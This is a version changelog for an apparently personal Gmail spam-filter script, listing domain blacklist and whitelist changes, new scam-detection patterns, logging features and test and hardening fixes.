Catch health/political spam miss (finrisex.com). Blacklist finrisex.com. Whitelist conservativebc.ca. Add MAHA to celebrity pattern + "report" as a trailing verb. Expand STOP imperative to include "putting/eating/ drinking". Add suppression conspiracy pattern ("watch before this gets buried"). Fix domain-list architecture: getBlacklist()/getWhitelist() now merge DEFAULT_DOMAINS directly at runtime so new source-code entries are live immediately after deploy — no manual refreshBlacklist() / refreshWhitelist() call needed ever again.

## v6.34.0

Add LockService guard to processInbox() — prevents overlapping executions when a run takes longer than the trigger interval. tryLock(0) skips (rather than queues) concurrent invocations.

## v6.33.0

Remove fixSheetHyperlinks() — one-time migration utility, already run. Dead code.

## v6.32.0

Spam intelligence logging — every detected spam is archived as a raw EML in Google Drive (Spam Intelligence/Detected/) and logged as a structured row in a Google Sheets spreadsheet (19 cols: timestamp, log type, IDs, Drive URL, sender info, rule fired, signals, and manual notes columns). False negatives supported via "SpamMissed" Gmail label — user labels escaped spam, next run logs and deletes it, populating a FALSE_NEGATIVE row. New functions: setupLogging() (one-time setup), checkFalseNegatives(), accumulateLogEntry(), flushSpamLog(), getOrCreateLogSubfolder(), getRuleFromSignals(), buildSignalsCsv(). Logging is fully non-blocking — any Drive/Sheets failure is caught and logged without affecting spam deletion. New OAuth scopes: drive, spreadsheets. Run setupLogging() once after deploy to authorize.

## v6.31.0

Blacklist 1stamericanpath.com (Pre-IPO investment spam mill). Fix stock price pattern to also match $X/share (slash separator).

## v6.30.0

Blacklist morningstockadviser. Add income-opportunity clickbait pattern (second/passive/extra/side income).

## v6.29.0

Security hardening — fix display-name spoofing bypass (whitelist/ blacklist now match against extracted email address only, not full From string). Add stripHtmlTags() HTML body fallback so BODY_CRYPTO_PATTERNS fire on HTML-only emails. Add Phase 5 edge case tests, Phase 6 performance benchmark, ReDoS analysis comment. Pin clasp@3.3.0 in CI. Delete stale archive/.

## v6.28.0

Catch homoglyph-obfuscated health spam (frontiercapitalreport.com). Add Unicode homoglyph pattern to CLICKBAIT_PATTERNS.

## v6.27.0

Comment pass + README/CI fixes for 1st-year CS student clarity.

## v6.26.0

Harden test parser — state machine bracket tracking, flag validation, pattern count cross-checks, parser self-tests.

## v6.25.0

Option B — test suite parses SpamDetector.gs directly (single source of truth). Tests extract all patterns at import time; no pattern duplication between source and tests.

## v6.24.0

L3/L5 review fixes — RFC2822_QUOTED_NAME constant, Rule 0→1 comments, maxAllowedEmailsPerRun/maxAllowedDaysToCheck into LIMITS, empty-domain guard on addToWhitelist/addToBlacklist, \uD835 surrogate explanation.

## v6.23.0

Extract BULK_EMAIL_FINGERPRINTS constant + isBulkEmail() helper. Fixes cleanseInbox() missing toLowerCase and test_spam_detector.py missing x-ses-.

## v6.22.0

Improve all comments for clarity at introductory CS level. Fix @version tag, rule numbering in header and docstrings, plain-English explanations for ReDoS, log injection, RFC 2822.

## v6.21.0

CS professor refactor — JSON.parse fallback on corrupt Script Properties, patterns to module-level constants, split analyzeMessage() into collectSignals()/makeVerdict(), named

LIMITS constants, boolean return type, rules renumbered 1-5, debugWhyFlagged() uses production pipeline, removed dead code.

## v6.20.0

Detect payload delivery scams — empty subject + attachment (Rule 5). Scam hides payload inside Excel/PDF; add scam_examples/ test phase.

## v6.19.0

Detect crypto airdrop/wallet-drainer scams via body patterns. Add crypto quantity pattern (\d+ $TICKER) and body-only airdrop/ connect-wallet check; each increments clickbaitCount → Rule 4.

## v6.18.0

Systemic RFC 2822 normalization fix. Normalize `from` once at top of signal collection; remove comma from marketing pattern (false positives on legit org names like "Bay Meadows, San Mateo").
